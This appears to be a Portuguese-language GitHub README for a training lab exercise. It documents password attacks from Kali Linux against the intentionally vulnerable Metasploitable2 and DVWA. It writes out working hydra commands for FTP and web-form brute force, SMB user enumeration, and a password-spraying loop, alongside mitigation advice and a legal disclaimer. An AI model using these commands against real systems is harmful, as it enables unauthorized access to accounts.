# desafiodiobruteforce
fazer teste de penetracao com kali linux e metaexploit

# Laboratório de Pentest – Kali Linux x Metasploitable2

> ⚠️ **Aviso legal / Disclaimer**
> Este projeto documenta testes de segurança realizados **exclusivamente em ambiente de laboratório controlado**, utilizando máquinas virtuais isoladas (Kali Linux como atacante e Metasploitable2 como alvo vulnerável, criado propositalmente para fins educacionais). Nenhum sistema de produção, de terceiros ou fora deste laboratório foi testado. As técnicas aqui descritas **não devem ser aplicadas contra sistemas sem autorização explícita por escrito**, sob risco de violação de leis locais (ex.: Lei 12.737/2012 no Brasil, Computer Fraud and Abuse Act nos EUA, etc).

---

## 📌 Objetivo

Demonstrar, em ambiente controlado, um fluxo básico de pentest ofensivo contra serviços intencionalmente vulneráveis do **Metasploitable2**, cobrindo:

1. Reconhecimento e varredura de portas/serviços
2. Força bruta em serviço **FTP**
3. Automação de tentativas de login em aplicação web (**DVWA**)
4. **Password spraying** e enumeração de usuários via **SMB**
5. Documentação e evidências (prints) de cada etapa

---

## 🧪 Ambiente de Laboratório

| Máquina | Função | IP (exemplo) | Observações |
|---|---|---|---|
| Kali Linux | Atacante | 192.168.56.101 | VirtualBox/VMware, rede isolada (host-only / NAT interno) |
| Metasploitable2 | Alvo | 192.168.56.102 | VM vulnerável oficial do Rapid7 |

**Configuração de rede:** ambas as VMs devem estar na mesma rede *host-only* ou *internal network*, sem acesso à internet/rede corporativa, para evitar qualquer risco de propagação.

### Ferramentas utilizadas
- `nmap` – reconhecimento de portas e serviços
- `hydra` – força bruta FTP e formulário web
- `enum4linux` / `smbclient` / `nmap scripts` – enumeração SMB
- `Burp Suite` (opcional) – análise de requisições do DVWA
- Wordlists: `rockyou.txt`, listas customizadas de usuários

---

## 🗂️ Estrutura sugerida do repositório

```
pentest-lab-metasploitable/
├── README.md
├── docs/
│   ├── 01-reconhecimento.md
│   ├── 02-ftp-bruteforce.md
│   ├── 03-dvwa-bruteforce.md
│   └── 04-smb-passwordspray.md
└── screenshots/
    ├── 01-nmap-scan.png
    ├── 02-ftp-hydra.png
    ├── 03-dvwa-burp.png
    ├── 04-smb-enum4linux.png
    └── 05-smb-spray-result.png
```

---

## 1️⃣ Reconhecimento (Nmap)

```bash
nmap -sC -sV -p- -oN nmap-full.txt 192.168.56.102
```

Documentar:
- Portas abertas (21/FTP, 80/HTTP, 139-445/SMB, etc.)
- Versões de serviço identificadas
- Observações relevantes (ex.: FTP anônimo habilitado)

📷 *Print sugerido: saída completa do nmap mostrando portas/serviços.*

```markdown
![Scan Nmap](screenshots/01-nmap-scan.png)
```

---

## 2️⃣ Força bruta em FTP

**Serviço:** vsftpd (porta 21)

```bash
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ftp://192.168.56.102
```

Ou com lista de usuários também:

```bash
hydra -L users.txt -P passwords.txt ftp://192.168.56.102 -t 4
```

Documentar:
- Comando executado e parâmetros (`-t` threads, wordlist usada)
- Tempo de execução
- Credencial válida encontrada (ex.: `msfadmin:msfadmin`)
- Print do terminal com `[21][ftp] host: ... login: ... password: ...`

📷 *Print sugerido: resultado positivo do Hydra.*

```markdown
![Força bruta FTP](screenshots/02-ftp-hydra.png)
```

---

## 3️⃣ Automação de tentativas de login no DVWA (força bruta web)

**Pré-requisito:** DVWA configurado com nível de segurança "low", acessível via navegador (ex.: `http://192.168.56.102/dvwa/login.php`).

1. Capturar a requisição de login (Burp Suite ou inspecionar formulário) para identificar os campos (`username`, `password`, token CSRF se houver).
2. Usar `hydra` com módulo `http-post-form`:

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.56.102 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -c 30 -t 4
```

> Se o DVWA tiver proteção CSRF ativa, documente como foi tratada (ex.: nível de segurança reduzido para o teste, ou uso de script Python com `requests.Session()` para manter o token).

Documentar:
- Campos do formulário identificados (print da requisição no Burp)
- Comando usado
- Resultado (usuário/senha válidos encontrados)
- Limitações observadas (bloqueio por tentativas, CAPTCHA, etc.)

📷 *Prints sugeridos: requisição interceptada + resultado do ataque.*

```markdown
![Interceptação Burp](screenshots/03-dvwa-burp.png)
```

---

## 4️⃣ Enumeração de usuários e Password Spraying em SMB

### 4.1 Enumeração de usuários

```bash
enum4linux -U 192.168.56.102
```

ou

```bash
nmap --script smb-enum-users -p 445 192.168.56.102
```

Documentar:
- Lista de usuários do sistema extraída (ex.: `msfadmin`, `user`, `postgres`, `service`, etc.)
- Compartilhamentos encontrados (`smbclient -L //192.168.56.102`)

📷 *Print sugerido: saída do enum4linux com usuários listados.*

```markdown
![Enumeração SMB](screenshots/04-smb-enum4linux.png)
```

### 4.2 Password Spraying

> Diferente de força bruta tradicional (muitas senhas por usuário), o *password spraying* testa **poucas senhas comuns contra muitos usuários**, reduzindo o risco de bloqueio de conta.

```bash
hydra -L users.txt -p "123456" smb://192.168.56.102
```

Ou repetindo para uma pequena lista de senhas comuns:

```bash
for pass in 123456 admin password msfadmin; do
  hydra -L users.txt -p "$pass" smb://192.168.56.102
done
```

Documentar:
- Lista de senhas usadas (poucas e comuns, simulando spraying real)
- Usuários com sucesso de autenticação
- Tempo/intervalo entre tentativas (boas práticas de spraying evitam lockout)

📷 *Print sugerido: resultado final mostrando combinações válidas.*

```markdown
![Password Spraying SMB](screenshots/05-smb-spray-result.png)
```

---

## 📊 Resumo dos resultados

| Vetor | Serviço | Resultado | Credenciais válidas |
|---|---|---|---|
| Força bruta | FTP (21) | ✅ Sucesso | msfadmin:msfadmin |
| Força bruta automatizada | HTTP (DVWA) | ✅ Sucesso | admin:password |
| Enumeração | SMB (445) | ✅ Usuários extraídos | — |
| Password spraying | SMB (445) | ✅/❌ (preencher) | — |

*(Preencha a tabela com os resultados reais obtidos no seu laboratório.)*

---

## 🛡️ Recomendações de mitigação

- Desabilitar login FTP anônimo e exigir senhas fortes
- Implementar bloqueio de conta após N tentativas (rate limiting) em formulários web
- Utilizar autenticação multifator (MFA) sempre que possível
- Restringir enumeração SMB (desabilitar null sessions, RestrictAnonymous)
- Monitorar logs de autenticação para detectar padrões de spraying (muitos usuários, poucas senhas, mesmo IP)

---

## 📚 Referências

- [Metasploitable2 – Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [Hydra – THC](https://github.com/vanhauser-thc/thc-hydra)

---

## ✅ Checklist antes de publicar no GitHub

- [ ] Remover IPs reais/externos, usar apenas IPs de lab (RFC1918)
- [ ] Remover qualquer credencial real de produção (usar apenas as do Metasploitable, que são públicas e didáticas)
- [ ] Confirmar que todos os prints são do ambiente de laboratório isolado
- [ ] Incluir o disclaimer legal no topo do README
- [ ] Revisar se wordlists/scripts anexados não contêm dados sensíveis

